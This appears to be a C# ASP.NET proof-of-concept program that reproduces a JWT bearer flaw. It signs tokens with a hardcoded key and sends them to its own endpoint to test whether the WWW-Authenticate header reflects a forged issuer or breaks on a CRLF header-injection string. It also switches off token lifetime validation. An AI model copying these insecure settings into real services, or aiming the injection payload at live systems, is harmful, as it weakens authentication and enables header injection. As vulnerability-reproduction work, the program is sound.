using System.Net.Http.Headers;
using System.Security.Cryptography;
using System.Text;
using Microsoft.AspNetCore.Authentication.JwtBearer;
using Microsoft.IdentityModel.Tokens;

var builder = WebApplication.CreateBuilder(args);

var key = Encoding.UTF8.GetBytes("DummySigningKeyThatIsLongEnoughForHmacSha256!");

builder.Services.AddAuthentication(JwtBearerDefaults.AuthenticationScheme)
    .AddJwtBearer(options =>
    {
        options.TokenValidationParameters = new TokenValidationParameters
        {
            ValidateIssuer = true,
            ValidIssuer = "valid-issuer",
            ValidateAudience = true,
            ValidAudience = "valid-audience",
            ValidateLifetime = false,
            IssuerSigningKey = new SymmetricSecurityKey(key)
        };
    });

builder.Services.AddAuthorization();

var app = builder.Build();

app.UseAuthentication();
app.UseAuthorization();

app.MapGet("/secure", () => "You are authorized!")
    .RequireAuthorization();

app.MapGet("/poc/leak", async (HttpContext ctx) =>
{
    var token = CreateJwt(key, issuer: "EVIL_ISSUER_LEAKED", audience: "valid-audience");
    return await SendAndCapture(ctx, token);
});

app.MapGet("/poc/crash", async (HttpContext ctx) =>
{
    var token = CreateJwt(key, issuer: "EVIL\n\rHeaderInjection", audience: "valid-audience");
    return await SendAndCapture(ctx, token);
});

app.Run();

static async Task<IResult> SendAndCapture(HttpContext ctx, string token)
{
    using var http = new HttpClient();
    var req = new HttpRequestMessage(HttpMethod.Get, $"{ctx.Request.Scheme}://{ctx.Request.Host}/secure");
    req.Headers.Authorization = new AuthenticationHeaderValue("Bearer", token);

    try
    {
        var resp = await http.SendAsync(req);
        var wwwAuth = resp.Headers.WwwAuthenticate.FirstOrDefault()?.ToString() ?? "(none)";
        var allHeaders = string.Join("\n", resp.Headers.Select(h => $"  {h.Key}: {string.Join(", ", h.Value)}"));
        return Results.Ok(new
        {
            statusCode = (int)resp.StatusCode,
            wwwAuthenticate = wwwAuth,
            allResponseHeaders = allHeaders,
            note = wwwAuth.Contains("EVIL") ? "LEAK: The WWW-Authenticate header reflects the user-supplied issuer/audience!" : "No leak detected"
        });
    }
    catch (HttpRequestException ex) when (ex.StatusCode is null)
    {
        return Results.Ok(new { error = $"Crash! {ex.Message}" });
    }
}

static string CreateJwt(byte[] key, string issuer, string audience)
{
    var header = "{\"alg\":\"HS256\",\"typ\":\"JWT\"}";
    var payload = $"{{\"iss\":\"{issuer}\",\"sub\":\"1234567890\",\"aud\":\"{audience}\"}}";

    var b64Header = Base64UrlEncode(Encoding.UTF8.GetBytes(header));
    var b64Payload = Base64UrlEncode(Encoding.UTF8.GetBytes(payload));
    var signingInput = $"{b64Header}.{b64Payload}";

    using var hmac = new HMACSHA256(key);
    var signature = hmac.ComputeHash(Encoding.UTF8.GetBytes(signingInput));

    return $"{b64Header}.{b64Payload}.{Base64UrlEncode(signature)}";
}

static string Base64UrlEncode(byte[] data) =>
    Convert.ToBase64String(data).TrimEnd('=').Replace('+', '-').Replace('/', '_');
